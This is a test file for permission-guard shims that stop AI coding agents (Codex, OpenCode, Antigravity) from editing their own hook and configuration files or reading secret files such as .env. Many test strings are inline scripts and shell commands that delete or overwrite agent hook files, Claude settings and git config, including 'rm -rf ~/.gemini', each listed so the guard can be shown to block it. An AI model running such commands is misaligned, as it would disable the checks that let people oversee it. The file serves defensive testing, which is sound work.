// #4002 install gates for the non-Claude guard shims: the fence and the secret rule reach their native edit and read
// tools (not only shell commands), the fence covers each adapter's own hook and config files, and a seat with CB_AGENT
// but no CB_ROLE never skips the role rules. Pure: real shim processes, no DB, no agent.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { editFence, editTargets, evaluate, secretPath } from '../kit/guard/core.mjs';
import { ADAPTERS } from '../cli/agents/index.ts';

const GUARD = fileURLToPath(new URL('../kit/guard/', import.meta.url));
const CB_ENV = ['CB_ROLE', 'CB_AGENT', 'CB_PROTECTED_BRANCHES', 'CB_ALLOW_ASK'];
function hook(shim: string, input: unknown, env: Record<string, string>) {
  const base: Record<string, string | undefined> = { ...process.env };
  for (const k of Object.keys(base)) if (CB_ENV.includes(k.toUpperCase())) delete base[k];
  const r = spawnSync(process.execPath, [join(GUARD, shim)], { input: JSON.stringify(input), encoding: 'utf8', env: { ...base, ...env } });
  assert.equal(r.status, 0, `exit ${r.status}: ${r.stderr}`);
  return JSON.parse(r.stdout);
}
// each shim's answer as allow (true) or the deny reason
const codex = (tool_name: string, tool_input: unknown, env: Record<string, string>, extra: Record<string, unknown> = {}) => {
  const o = hook('shim-codex.mjs', { hook_event_name: 'PreToolUse', tool_name, tool_input, ...extra }, env);
  return o.hookSpecificOutput ? (o.hookSpecificOutput.permissionDecisionReason as string) : true;
};
const opencode = (tool: string, args: unknown, env: Record<string, string>) => {
  const o = hook('shim-opencode.mjs', { tool, args, sessionID: 's' }, env);
  return o.decision === 'block' ? (o.reason as string) : true;
};
const agy = (name: string, args: unknown, env: Record<string, string>, cwd: string) => {
  const o = hook('shim-agy.mjs', { toolCall: { name, args }, cwd, workspacePaths: [cwd] }, env);
  return o.decision === 'allow' ? true : (o.reason as string);
};
const CODEX = { CB_AGENT: 'codex', CB_ROLE: 'builder' }, OPENCODE = { CB_AGENT: 'opencode', CB_ROLE: 'builder' }, AGY = { CB_AGENT: 'agy', CB_ROLE: 'builder' };
const patch = (...files: string[]) => `*** Begin Patch\n${files.map((f) => `*** Update File: ${f}\n@@\n-a\n+b`).join('\n')}\n*** End Patch`;

// Every agent's own guard and config files, as the adapters name them, plus the Claude fence and a secret file.
const FENCED = ['~/.codex/hooks.json', 'C:\\Users\\someone\\.codex\\config.toml', '/home/someone/.codex/review.config.toml',
  '.agents/hooks.json', '/home/someone/.config/opencode/plugins/cb-guard.js', '/home/someone/.config/opencode/opencode.jsonc',
  'opencode.json', '~/.gemini/antigravity-cli/settings.json', '~/.gemini/config/hooks.json', '~/.claude/settings.json',
  '/home/someone/.claude-board/guard/core.mjs', '.env', '/tmp/cb-seat-0a1b2c3d4e5f.opencode.json'];
const ORDINARY = ['src/app.ts', 'docs/codex-notes.md', 'packages/opencode-client/index.ts', '.claude/skills/x/SKILL.md', '.agents/rules/style.md'];

test('Codex apply_patch, Edit and Write: a fence or secret target is denied, an ordinary one allowed, none denied', () => {
  for (const f of FENCED) {
    assert.match(String(codex('apply_patch', { command: patch('src/ok.ts', f) }, CODEX)), /fence|secret file/, `apply_patch ${f}`);
    assert.match(String(codex('apply_patch', { command: ['apply_patch', patch(f)] }, CODEX)), /fence|secret file/, `apply_patch argv ${f}`);
    assert.match(String(codex('Write', { file_path: f, content: 'x' }, CODEX)), /fence|secret file/, `Write ${f}`);
  }
  for (const f of ORDINARY) assert.equal(codex('apply_patch', { command: patch(f) }, CODEX), true, f);
  assert.equal(codex('Edit', { file_path: 'src/app.ts', old_string: 'a', new_string: 'b' }, CODEX), true);
  // a move into a fence path, and a relative name resolved against the hook's cwd
  assert.match(String(codex('apply_patch', { command: '*** Begin Patch\n*** Update File: a.json\n*** Move to: .codex/hooks.json\n*** End Patch' }, CODEX)), /fence/);
  assert.match(String(codex('apply_patch', { command: patch('hooks.json') }, CODEX, { cwd: '/home/someone/.codex' })), /fence/);
  // no target the guard can read: denied (it was an allow before)
  assert.match(String(codex('apply_patch', { command: '*** Begin Patch\n*** End Patch' }, CODEX)), /target path/);
  assert.match(String(codex('apply_patch', {}, CODEX)), /target path/);
});

test('OpenCode edit tools: a fence or secret target is blocked, an ordinary one allowed, none blocked', () => {
  for (const f of FENCED) {
    for (const t of ['edit', 'write', 'multiedit']) assert.match(String(opencode(t, { filePath: f }, OPENCODE)), /fence|secret file/, `${t} ${f}`);
    assert.match(String(opencode('patch', { patchText: patch(f) }, OPENCODE)), /fence|secret file/, `patch ${f}`);
  }
  for (const f of ORDINARY) assert.equal(opencode('write', { filePath: f, content: 'x' }, OPENCODE), true, f);
  assert.match(String(opencode('edit', {}, OPENCODE)), /target path/);
});

test('OpenCode read tools: a secret file is blocked for a seat; other reads, the fence files included, pass', () => {
  for (const t of ['read', 'grep', 'glob', 'list']) {
    assert.match(String(opencode(t, { filePath: '.env', path: '.env' }, OPENCODE)), /secret file/, t);
    assert.equal(opencode(t, { filePath: 'src/app.ts', path: 'src' }, OPENCODE), true, t);
  }
  assert.match(String(opencode('read', { filePath: '/tmp/cb-seat-0a1b2c3d4e5f.opencode.json' }, OPENCODE)), /secret file/);
  assert.equal(opencode('read', { filePath: '/home/someone/.codex/hooks.json' }, OPENCODE), true);
  // a file glob: grep's include and glob's pattern; grep's pattern is the searched text, not a file
  assert.match(String(opencode('grep', { pattern: 'API', include: '**/.env' }, OPENCODE)), /secret file/);
  assert.match(String(opencode('glob', { pattern: '.env*' }, OPENCODE)), /secret file/);
  assert.equal(opencode('grep', { pattern: '.env', include: '*.ts' }, OPENCODE), true);
  assert.equal(opencode('glob', { pattern: 'src/**/*.ts' }, OPENCODE), true);
});

test('shell writes to another agent\'s hook or config file are fenced for every shim; reads pass', () => {
  for (const cmd of ['echo {} > ~/.codex/hooks.json', 'echo [features] > ~/.codex/config.toml', 'rm ~/.config/opencode/plugins/cb-guard.js',
    'cp x.json .agents/hooks.json', 'rm -rf ~/.gemini', 'cd ~/.codex && echo {} > hooks.json', 'sed -i s/a/b/ opencode.json']) {
    assert.match(String(codex('Bash', { command: cmd }, CODEX)), /fence/, `codex ${cmd}`);
    assert.match(String(opencode('bash', { command: cmd }, OPENCODE)), /fence/, `opencode ${cmd}`);
  }
  const ws = mkdtempSync(join(tmpdir(), 'cb-fence-agy-'));
  try {
    assert.match(String(agy('run_command', { CommandLine: 'echo {} > .agents/hooks.json' }, AGY, ws)), /fence/);
    assert.equal(agy('run_command', { CommandLine: 'cat .agents/hooks.json' }, AGY, ws), true);
  } finally {
    rmSync(ws, { recursive: true, force: true });
  }
  for (const cmd of ['cat ~/.codex/config.toml', 'ls ~/.gemini', 'git log -- docs/opencode-notes.md']) assert.equal(codex('Bash', { command: cmd }, CODEX), true, cmd);
  // the seat's OpenCode password file is a secret for a shell read too
  assert.match(String(codex('Bash', { command: 'cat /tmp/cb-seat-0a1b2c3d4e5f.opencode.json' }, CODEX)), /secret file/);
});

test('the fence names every path the adapters install to or configure (a new adapter path is fenced or this fails)', () => {
  for (const [kind, a] of Object.entries(ADAPTERS)) {
    if (kind === 'claude') continue;
    for (const p of ['win32', 'darwin', 'linux'] as const) {
      const g = a.guardInstallSpec('/home/someone/board', p);
      assert.ok(editFence(g.targetPath), `${kind} hook target ${g.targetPath} on ${p}`);
      const pre = a.trustSpec(['/home/someone/w'], p).preseedPath;
      if (pre) assert.ok(editFence(pre), `${kind} trust file ${pre}`);
    }
  }
  assert.ok(editFence('~/.config/opencode/opencode.jsonc')); // where OpenCode's question tool is turned off
  assert.ok(secretPath('cb-seat-0a1b2c3d4e5f.opencode.json'));
});

test('editTargets reads path keys and patch headers, recursively; evaluate blocks an edit it cannot see', () => {
  assert.deepEqual(editTargets({ command: ['apply_patch', patch('a.ts', 'b/c.ts')] }), ['a.ts', 'b/c.ts']);
  assert.deepEqual(editTargets({ filePath: 'x.ts', edits: [{ oldString: 'a' }] }), ['x.ts']);
  assert.deepEqual(editTargets({ content: 'no file here' }), []);
  assert.equal(evaluate({ tool: 'edit', role: 'builder', paths: [] }).allow, false);
  assert.equal(evaluate({ tool: 'edit', role: 'builder', paths: ['src/a.ts'] }).allow, true);
  // a Claude seat passes no paths: its edit rule is unchanged (kit/permissions denies the fence paths to Edit/Write)
  assert.equal(evaluate({ tool: 'edit', role: 'builder' }).allow, true);
  // no role (a hand-started session): only the base rules, as for shell commands
  assert.equal(evaluate({ tool: 'edit', role: null, paths: ['~/.codex/hooks.json'] }).allow, true);
});

test('a seat with CB_AGENT but no CB_ROLE is blocked by the Codex and OpenCode shims; a pane with neither keeps the base rules', () => {
  for (const tool of [['Bash', { command: 'ls' }], ['apply_patch', { command: patch('src/a.ts') }]] as const) {
    assert.match(String(codex(tool[0], tool[1], { CB_AGENT: 'codex' })), /CB_ROLE is not set/, tool[0]);
    assert.equal(codex(tool[0], tool[1], {}), true, `hand-started ${tool[0]}`);
  }
  assert.match(String(opencode('bash', { command: 'ls' }, { CB_AGENT: 'opencode' })), /CB_ROLE is not set/);
  assert.match(String(opencode('write', { filePath: 'src/a.ts' }, { CB_AGENT: 'opencode', CB_ROLE: ' ' })), /CB_ROLE is not set/);
  assert.equal(opencode('bash', { command: 'ls' }, {}), true);
  // the role rules then apply as for any seat
  assert.match(String(codex('Bash', { command: 'git push origin feat/x' }, { CB_AGENT: 'codex', CB_ROLE: 'reviewer' })), /^Blocked by role \(reviewer\)/);
});

// Review 68-I1: git is a writer only through its write subcommands, so reads naming a fenced file pass (on main they blocked,
// .claude/settings.json included); a repo's own .codex, .agents/hooks.json, opencode.json and .opencode stay fenced
// anywhere, while .gemini and .config/opencode are fenced only under a home folder.
test('the fence lets read-only git and a repo .gemini through; git and formatter writes to the repo-level names stay fenced', () => {
  const allowed = ['git diff -- opencode.json', 'git log --oneline -- opencode.json', 'git show HEAD:opencode.json', 'git blame opencode.jsonc',
    'git grep -n opencode.json', 'git status .opencode', 'git diff .gemini/styleguide.md', 'git log -p -- .codex', 'git -C /r log -- opencode.json',
    'cd ~/.codex && git log', 'git diff .claude/settings.json', 'git -C ~/.claude status', 'curl -s https://h.example/.agents/hooks.json -o /tmp/h.json',
    'git add .gemini/styleguide.md', 'git checkout -- .gemini/config.yaml', 'echo x > .gemini/styleguide.md', 'cd .gemini && echo x > styleguide.md'];
  const fenced = ['git add opencode.json', 'git add .codex/config.toml', 'git rm --cached .opencode/plugins/x.js', 'git -C ~/.claude checkout -- settings.json',
    'cd ~/.claude && git apply p.diff', 'git -c core.x=y checkout main -- .agents/hooks.json', 'git diff --output=/home/u/.codex/hooks.json',
    'pnpm exec prettier --write opencode.json', 'npx prettier -w .codex/config.toml', 'echo x > $HOME/.gemini/config/hooks.json',
    String.raw`echo x > $env:USERPROFILE\.gemini\antigravity-cli\settings.json`, 'rm -rf /Users/me/.config/opencode/plugins', 'cd ~/.gemini && echo x > y'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const c of allowed) assert.equal(evaluate({ tool: 'shell', command: c, role }).allow, true, `${role}: ${c}`);
    for (const c of fenced) assert.equal(evaluate({ tool: 'shell', command: c, role }).allow, false, `${role}: ${c}`);
  }
  assert.equal(editFence('.gemini/styleguide.md'), null);
  assert.equal(editFence('/repo/.gemini/config.yaml'), null);
  for (const p of ['~/.gemini/config/hooks.json', '/home/u/.gemini/x', String.raw`C:\Users\u\.config\opencode\plugins\x.js`, '.codex/hooks.json', '.opencode/plugins/x.js']) assert.ok(editFence(p), p);
});

// #5086: an inline script's own ; & | and newlines cut it into pieces, and no piece both ran code and wrote
const CODE_WRITES = [
  `python -c "import os; os.remove('.codex/hooks.json')"`,
  `python3 -c 'import os;os.unlink("/home/u/.codex/hooks.json")'`,
  `node -e "const fs=require('fs'); fs.rmSync('.claude/settings.json')"`,
  "python3 - <<'EOF'\nimport os\nos.remove(\n  '.codex/hooks.json')\nEOF",
  `node -e "for (let i = 0; i < 1; i++) { require('fs').writeFileSync('opencode.json', '{}') }"`,
  `node -e "const fs=require('fs'); fs.rm('.codex/hooks.json', () => {})"`,
  `python -c "import shutil; shutil.rmtree('/home/u/.codex')"`,
  `python -c "ok = 1 | 2 & 3; open('.agents/hooks.json', 'w')"`,
  'python -c "\nimport os\nos.remove(\'.codex/hooks.json\')\n"',
  "python3 - <<'EOF'\nimport os\nos.remove('.codex/hooks.json')\nEOF",
  "python <<EOF\nimport os; os.remove('opencode.json')\nEOF",
  "cd /w && node <<'JS'\nconst fs = require('fs')\nfs.writeFileSync('.claude/settings.local.json', '{}')\nJS",
  `env X=1 python -I -c "import os; os.remove('.codex/hooks.json')"`,
  `cd ~/.codex && python -c "import os; os.remove('hooks.json')"`,
  `bash -c "python3 -c 'import os, sys; os.remove(sys.argv[1])' .codex/hooks.json"`,
  `ssh host "node -e 'const fs = require(1); fs.unlinkSync(process.argv[1])' opencode.json"`,
  `ruby -e "a = 1; File.delete('.codex/hooks.json')"`,
  `perl -e 'my $x; unlink ".codex/hooks.json";'`,
  // #5093: the interpreter spelled with its folder, .exe or a version
  `/usr/bin/python3 -c "open('.codex/hooks.json','w').write('{}')"`,
  `python.exe -c "open('opencode.json','w')"`,
  `python3.12 -c "import os; os.remove('.codex/hooks.json')"`,
  `node.exe -e "require('fs').writeFileSync('.claude/settings.json','{}')"`,
  `"C:/Program Files/Python312/python.exe" -c "open('.codex/hooks.json','w')"`,
  `"C:/Program Files/nodejs/node.exe" -e "const fs=require('fs'); fs.rmSync('opencode.json')"`,
  `& 'C:\\Program Files\\Python312\\python.exe' -c "import os; os.remove('.codex/hooks.json')"`,
  `cd ~/.codex && /usr/local/bin/python3.11 -c "import os; os.remove('hooks.json')"`,
  `/c/tools/py.exe -c "import shutil; shutil.rmtree('.codex')"`,
  // the path kept in a name by one statement and written through it by a later one
  `node -e "const f = 'opencode.json'; require('fs').writeFileSync(f, '{}')"`,
  `python -c "p = '.codex/hooks.json'; open(p, 'w').write('{}')"`,
  "python3 - <<'EOF'\nfrom pathlib import Path\np = Path('.codex/hooks.json')\np.write_text('{}')\nEOF",
  `python3 -c "import os; target = os.path.expanduser('~/.codex/hooks.json'); os.replace('/tmp/x', target)"`,
  `node -e "const path = require('path'); const out = path.join(home, '.claude/settings.json'); fs.copyFileSync('x', out)"`,
  `perl -e 'my $f = ".codex/hooks.json"; unlink $f;'`,
  // judged as python3 -c is today, whose write words reach further than a statement's
  `python.exe -c "json.dump({}, open(sys.argv[1], mode))" .codex/hooks.json`,
  `"/opt/py 3/bin/python3.13" -c "json.dump({}, handle)" opencode.json`,
  // PR 302 review: a quoted interpreter with no folder
  `& 'node' -e "1; require('fs').writeFileSync('.claude/settings.json','x')"`,
  `& "python" -c "x=1; open('opencode.json','w')"`,
  `'python3' -c 'a = 1; import os; os.remove(".codex/hooks.json")'`,
  // a bracket inside a string or a comment ends no statement and opens none
  "python3 - <<'EOF'\nwith open(')'[:0] +\n  '.claude/settings.json', 'w') as f:\n    f.write('x')\nEOF",
  `python -c "x = ']'; open('.codex/hooks.json' if x else '', 'w')"`,
  "python3 - <<'EOF'\nimport os\nos.remove(  # why )\n  '.codex/hooks.json')\nEOF",
  "node <<'JS'\nrequire('fs').writeFileSync(/\\)/.source +\n  '.claude/settings.json', '{}')\nJS",
  "python3 - <<'EOF'\nopen('''a )''' and\n  'opencode.json', 'w')\nEOF",
  `python -c "print(\\")\\"); open('opencode.json','w')"`,
  // more writers
  `python3 -c "from shutil import rmtree; rmtree('.codex')"`,
  `python -c "from os import remove; remove('.codex/hooks.json')"`,
  `python -c "from shutil import copyfile; copyfile('x', '.codex/hooks.json')"`,
  `python -c "__import__('os').remove('.codex/hooks.json')"`,
  `python -c "from pathlib import Path; Path('.codex/hooks.json').open('w').write('{}')"`,
  `python -c "import pathlib; p = pathlib.Path('opencode.json'); p.open(mode='a')"`,
  `deno eval "const a = 1; Deno.writeTextFileSync('opencode.json','{}')"`,
  `deno eval "const a = 1; await Deno.remove('.codex/hooks.json')"`,
  `bun -e "const a = 1; await Bun.write('opencode.json','{}')"`,
  `ruby -e "a = 1; IO.write('.codex/hooks.json','{}')"`,
  `node -e "const fs = require('fs'); fs.createWriteStream('.claude/settings.json')"`,
  `node -e "const f = 'opencode.json'; require('fs').createWriteStream(f)"`,
  `deno eval "const f = 'opencode.json'; await Deno.writeTextFile(f, '{}')"`,
  `python -c "from os import remove; f = '.codex/hooks.json'; remove(f)"`,
  // with #5058: after a cd to a parent of the machine-wide folder, the code's relative names count as the shell's do
  `cd /c/ProgramData; python -c "import os; open('opencode/plugins/x.js','w').write('x')"`,
  `cd /etc && node -e "const fs = require('fs'); fs.writeFileSync('opencode/plugins/x.js', 'x')"`,
  `cd "$PROGRAMDATA"; python3 - <<'EOF'\nimport os\nos.makedirs(\n  'opencode/plugins')\nEOF`,
  `pushd /c/ProgramData; pushd /tmp; popd; python -c "a = 1; open('opencode/plugins/x.js','w')"`,
  // a triple quote written with escapes inside the shell's double quotes (the replay found it crashing the reader)
  `python -c "x = \\"\\"\\"a ( \\"\\"\\"; open('.codex/hooks.json','w')"`,
  `python -c "x = \\'\\'\\'a\\'\\'\\'; open('opencode.json','w')"`,
  // second PR 302 review: a ) in a JS comment or a regex after a keyword closes nothing
  "node - <<'JS'\nrequire('fs').writeFileSync( // )\n  '.claude/settings.json','x')\nJS",
  "node - <<'JS'\nrequire('fs').writeFileSync( /* ) */\n  '.claude/settings.json','x')\nJS",
  "node - <<'JS'\nrequire('fs').writeFileSync(typeof /\\)/ +\n  '.claude/settings.json', 'x')\nJS",
  `node -e "class A { #n = 1 }; require('fs').writeFileSync('opencode.json','{}')"`,
  `python -c "a = 10 // 3; open('opencode.json','w')"`,
  `perl -e 'my @a; print $#a; unlink ".codex/hooks.json";'`,
  // a writer call name and the path anywhere in one statement, however the call nests and whatever the receiver is
  `python -c "import os; open(os.path.join(os.getcwd(), '.claude/settings.json'), 'w')"`,
  "python3 - <<'EOF'\nopen(  # )\n  '.claude/settings.json', 'w')\nEOF",
  `python -c "import os as o; o.remove('.claude/settings.json')"`,
  `python -c "import os as o; o.replace('/tmp/x', '.claude/settings.json')"`,
  `python -c "import os as o; p = 'opencode.json'; o.remove(p)"`,
  `node -e "const fs=require('fs'); fs.openSync('.claude/settings.json','w')"`,
  `node -e "const f = 'opencode.json'; require('fs').openSync(f, 'a')"`,
  `node -e "let a = 1; require('fs').open('opencode.json', { flags: 'w' }, cb)"`,
  `python -c "import os; os.open('.codex/hooks.json', os.O_WRONLY | os.O_CREAT)"`,
  `perl -e 'my $x; open(F, ">", ".codex/hooks.json");'`,
  `python -c "import io; io.open(str(Path(a(b('.codex')))), encoding='utf8', mode='r+')"`,
  // Python's # needs no blank before it
  "python3 - <<'EOF'\nopen(name#)\n  or '.claude/settings.json', 'w')\nEOF",
  // the shell's own $# and ${#x} inside its double quotes start no comment
  'python -c "n = ${#files[@]}; open(\'.codex/hooks.json\',\'w\')"',
  'python -c "n = $#; import os; os.remove(\'opencode.json\')"',
  // third PR 302 review: what the reader takes for a comment but holds a quote stays, as it may be a string or a literal
  "python3 - <<'EOF'\nopen(f'{'#'}' and '.claude/settings.json', 'w')\nEOF",
  `node -e "if (1) /a\\//.test('a') || require('fs').writeFileSync('.claude/settings.json','x')"`,
  "node - <<'JS'\nif (1) /a\\//.test('a') || require('fs').writeFileSync(\n  '.claude/settings.json','x')\nJS",
  "node - <<'JS'\nif (1) /a\\//.test('a'); const p = '.claude/settings.json'\nrequire('fs').writeFileSync(p, 'x')\nJS",
  // and a ) in such a comment still closes nothing opened before it
  "python3 - <<'EOF'\nopen(  # ) isn't the end\n  '.claude/settings.json', 'w')\nEOF",
  "node - <<'JS'\nrequire('fs').writeFileSync( // ) 'x'\n  '.claude/settings.json','x')\nJS",
  "node - <<'JS'\nrequire('fs').writeFileSync( /* ) \"x\" ] */\n  '.claude/settings.json','x')\nJS",
  "node - <<'JS'\n// the `settings file\nrequire('fs').writeFileSync(\n  `.claude/settings.json`,'x')\nJS",
  // PR 302 final check: such a comment is also read whole to the line's end, so what follows its ; closes nothing
  "python3 - <<'EOF'\nopen(  # it's; )\n  '.claude/settings.json', 'w')\nEOF",
  "node - <<'JS'\nrequire('fs').writeFileSync(\n  // it's; )\n  '.claude/settings.json','x')\nJS",
  "node - <<'JS'\nrequire('fs').writeFileSync( // it's; )\n  '.claude/settings.json','x')\nJS",
  "python3 - <<'EOF'\nimport shutil\nshutil.rmtree(  # it's old; drop ] ) now; )\n  '.codex')\nEOF",
  "node - <<'JS'\nfs.writeFileSync(path.join(\n  // 'a'; b ); c )\n  '.claude', 'settings.json'), 'x', '.claude/settings.json')\nJS",
];
const CODE_FINE = [
  // a comment with a quote and a ; keeps the lines around it apart
  "python3 - <<'EOF'\n# the file (it's here; see below)\nprint(open('.claude/settings.json').read())\nopen('/tmp/o', 'w').write('x')\nEOF",
  "node - <<'JS'\n// it's read here; written below\nconsole.log(require('fs').readFileSync('opencode.json', 'utf8'))\nrequire('fs').writeFileSync('/tmp/o', 'x')\nJS",
  // a comment with a quote and a bracket that runs on over two lines keeps later statements apart
  "python3 - <<'EOF'\n# the file (it's the one\n# with settings)\nprint(open('.claude/settings.json').read())\nopen('/tmp/o', 'w').write('x')\nEOF",
  "node - <<'JS'\n// the file (it's the one\n// with settings)\nconsole.log(require('fs').readFileSync('opencode.json', 'utf8'))\nrequire('fs').writeFileSync('/tmp/o', 'x')\nJS",
  // a docs edit that only puts the name into text, statement by statement
  "python3 - <<'EOF'\ns = open('docs.md').read()\ns = s.replace('old', 'see .claude/settings.json')\nopen('docs.md', 'w').write(s)\nEOF",
  "python3 - <<'EOF'\nnew = '.claude/settings.json'\ns = open('docs.md').read().replace('x', new)\nopen('docs.md', 'w').write(s)\nEOF",
  // second PR 302 review: a comment names no path
  "python3 - <<'EOF'\nimport os\nos.remove('build/x.tmp')  # not .claude/settings.json\nEOF",
  "node - <<'JS'\nconst fs = require('fs')\nfs.writeFileSync('/tmp/o', '1') // see opencode.json\nJS",
  "node - <<'JS'\nfs.rmSync('build/x') /* opencode.json */\nJS",
  // text methods and an argument-free copy write nothing; floor division is no comment
  "python3 - <<'EOF'\nx = open('.claude/settings.json').read().replace('a', 'b')\nprint(x)\nEOF",
  "python3 - <<'EOF'\nimport json\nd = json.load(open('opencode.json')).copy()\nEOF",
  "python3 - <<'EOF'\nhalf = 10 // 2; print(open('opencode.json', encoding='utf-8').read(), half)\nEOF",
  `python -c "x = 1; y = \\"\\"\\"doc\\"\\"\\"; open('/tmp/o','w'); print('.codex/hooks.json')"`,
  `python -c "y = \\"\\"\\"never closed; print('.codex/hooks.json')"`,
  `cd /c/ProgramData; python -c "import os; print(open('opencode/plugins/x.js').read())"`,
  `cd /c/ProgramData; cd /tmp; python -c "a = 1; open('opencode/notes.txt','w')"`,
  // PR 302 review: a bracket inside a string or a comment keeps later statements apart
  "python3 - <<'EOF'\ns = 'x'\ns = s.replace('a (', 'b')\nprint('.claude/settings.json stays')\nopen('notes.md', 'w').write(s)\nEOF",
  "python3 - <<'EOF'\n# see (the docs\nprint('.claude/settings.json')\nopen('notes.md', 'w').write('x')\nEOF",
  "node <<'JS'\n// a [ left open\nconst a = 'x'.replace(/'/g, '(')\nconsole.log('.claude/settings.json')\nrequire('fs').writeFileSync('/tmp/o', a)\nJS",
  "python3 - <<'EOF'\n\"\"\"\ndocs ( here\n\"\"\"\nprint('opencode.json')\nopen('/tmp/o', 'w').write('x')\nEOF",
  `python -c "print(\\"(\\"); print('opencode.json'); open('/tmp/o','w')"`,
  `python -c "from pathlib import Path; print(Path('.codex/hooks.json').open().read())"`,
  `deno eval "const a = 1; console.log(await Deno.readTextFile('opencode.json'))"`,
  // a name that holds a fence path and is read, or written elsewhere as data; another name written
  `python -c "p = '.codex/hooks.json'; d = open(p).read(); open('/tmp/o', 'w').write(d)"`,
  `python -c "p = 'opencode.json'; open('/tmp/o', 'w').write(p)"`,
  `node -e "const f = 'opencode.json'; require('fs').writeFileSync('/tmp/o', f)"`,
  `python3 -c "import os; src = '.codex/hooks.json'; out = '/tmp/o'; os.replace('/tmp/x', out)"`,
  "python3 - <<'EOF'\nimport json\ncfg = json.load(open('opencode.json'))\nwith open('/tmp/o', 'w') as fh:\n    json.dump(cfg, fh)\nEOF",
  // #5093: such a spelling that only reads, and the word as part of a folder or a search
  `"C:/Program Files/Python312/python.exe" -c "print(open('opencode.json').read())"`,
  `/usr/bin/python3 -c "import json; print(json.load(open('.codex/hooks.json')))"`,
  '/usr/bin/python3 tools/report.py .codex/hooks.json',
  "grep -rn 'rmtree' /usr/lib/python3.12/ .codex",
  'which python3.12; cat opencode.json',
  // code that looks like a cut git call once its statements stand alone: the raw reading already judged the shell
  "python3 - <<'EOF'\ns = '$g (a'\nprint(s, '.claude/settings.json')\nEOF",
  "python3 - <<'EOF'\nx = f('$g',\n  'a; b', 'opencode.json')\nEOF",
  "python3 - <<'EOF'\nprint($a,\n  $(b\n  )) # opencode.json\nEOF",
  // #7230: single-quoted, so the shell expands nothing; double-quoted, $(x; ...) is a real substitution the guard cannot read
  "node -e 'log($bin,\n \"$(x;\", \"opencode.json\")'",
  // a statement that only reads or prints, though it says replace or dumps, in or after a fenced folder
  `cd ~/.claude && python3 -c "import json; d = json.load(open('settings.json')); print(json.dumps(d))"`,
  "python3 - <<'EOF'\ns = open('.claude/settings.json').read()\nprint(s.replace('a', 'b'))\nEOF",
  "cd ~/.claude && python3 - <<'EOF'\nimport json\nrows = []\nrows.append(1)\nprint(json.dumps(rows))\nEOF",
  `node -e "const s = require('fs').readFileSync('opencode.json', 'utf8'); console.log(s.replace(/a/g, 'b'))"`,
  // one statement reads the fenced file, another writes elsewhere
  "python3 - <<'EOF'\nimport json\nd = json.load(open('/home/u/.claude/projects/x/a.json'))\nopen('/tmp/out.json', 'w').write(json.dumps(d))\nEOF",
  `node -e "const fs=require('fs'); const d=fs.readFileSync('.codex/hooks.json','utf8'); fs.writeFileSync('/tmp/x', d)"`,
  'python -c "\nfor line in open(\'opencode.json\'):\n    print(line)\nopen(\'build/x\', \'w\').close()\n"',
  "cat > notes.md <<'EOF'\npython writes nothing here; see .codex/hooks.json\nEOF",
  `python -c "import json; print(json.load(open('.codex/hooks.json')))"`,
  `node -e "const fs = require('fs'); console.log(fs.readFileSync('opencode.json', 'utf8'))"`,
  'rg "python|node|write" .codex/', 'grep -nE "node;remove|unlink" .claude/settings.json', `rg -n "import os; os.remove" kit/ .codex/`,
  `python -c "import os; os.remove('build/x.tmp')"; cat .codex/hooks.json`, `python -c "import os; os.remove('build/x.tmp')" && cat .codex/hooks.json`,
  'node build.js --write && cat opencode.json', `node -e "let a = 1; console.log(a)" | tee out.log; cat .codex/hooks.json`,
  "python3 - <<'EOF'\nimport json\nprint(json.load(open('.codex/hooks.json')))\nEOF",
  "python3 - <<'EOF'\nimport os\nos.remove('build/x.tmp')\nEOF\ncat .codex/hooks.json",
  'echo "then python -c; remove nothing" && cat .codex/hooks.json',
  `# python's turn\ncat .codex/hooks.json`,
];
test('#5086: an inline script that writes a fenced path is refused however its code is punctuated; reads stay open', () => {
  for (const c of CODE_WRITES) assert.match(String(evaluate({ tool: 'shell', command: c, role: 'builder' }).reason), /fence/, `must block: ${c}`);
  for (const c of CODE_FINE) {
    const v = evaluate({ tool: 'shell', command: c, role: 'builder' });
    assert.equal(v.allow, true, `must allow: ${c} (${v.reason})`);
  }
});

// PR 302 review: a git config file too
test('#5086: an inline script that writes a git config file is refused; reads stay open', () => {
  for (const c of [`python.exe -c "open('.git/config','w')"`, `python -c "import os; open('.git/config','w')"`,
    `& 'node' -e "const fs = require('fs'); fs.appendFileSync('.git/config', 'x')"`, `/usr/bin/python3.12 -c "open('/home/u/.gitconfig','a')"`,
    `python -c "p = '.git/config'; open(p, 'w')"`, "python3 - <<'EOF'\nimport os\nos.remove('.git/config')\nEOF"]) {
    assert.match(String(evaluate({ tool: 'shell', command: c, role: 'builder' }).reason), /git config file/, `must block: ${c}`);
  }
  for (const c of [`python -c "import os; print(open('.git/config').read())"`, `git config --get user.name; python -c "a = 1; print(a)"`,
    `python -c "d = open('.git/config').read(); open('/tmp/o','w').write(d)"`, 'cat .git/config']) {
    const v = evaluate({ tool: 'shell', command: c, role: 'builder' });
    assert.equal(v.allow, true, `must allow: ${c} (${v.reason})`);
  }
});

test('#5086: no mix of quotes, comments and brackets in an inline script breaks the reader', () => {
  const parts = ['"', "'", '\\"', "\\'", '\x60', '#', '//', '/', '/*', '*/', '(', ')', '[', ']', ';', '&', '|', '\n', ' ', '\\', '=', 'x', '.codex/x ', 'open(', 'w', 'typeof ', 'import os as o', ','];
  let seed = 7;
  const next = (n: number) => { seed = (seed * 48271) % 2147483647; return seed % n; };
  for (let i = 0; i < 20000; i++) {
    const code = Array.from({ length: 1 + next(24) }, () => parts[next(parts.length)]).join('');
    for (const c of [`python -c "${code}" .codex/x .git/config`, `python3 - <<'EOF'\n${code}\nEOF\n# .codex/x .git/config`, `node - <<'EOF'\n${code}\nEOF\n# .codex/x .git/config`]) {
      assert.doesNotMatch(String(evaluate({ tool: 'shell', command: c, role: 'builder' }).reason), /guard error/, JSON.stringify(c));
    }
  }
});

test('#5086: long inline scripts are judged in time', () => {
  const kb = (s: string) => s.repeat(Math.ceil(100000 / s.length));
  for (const c of ['python -c "' + kb('a; ') + '" .codex/x', 'python -c "' + kb('\\"') + ' .codex/x', 'python "' + kb('\\" ') + '.codex/x', kb('python <<A\n') + '.codex/x', kb("node 'a;' ") + '.codex/x',
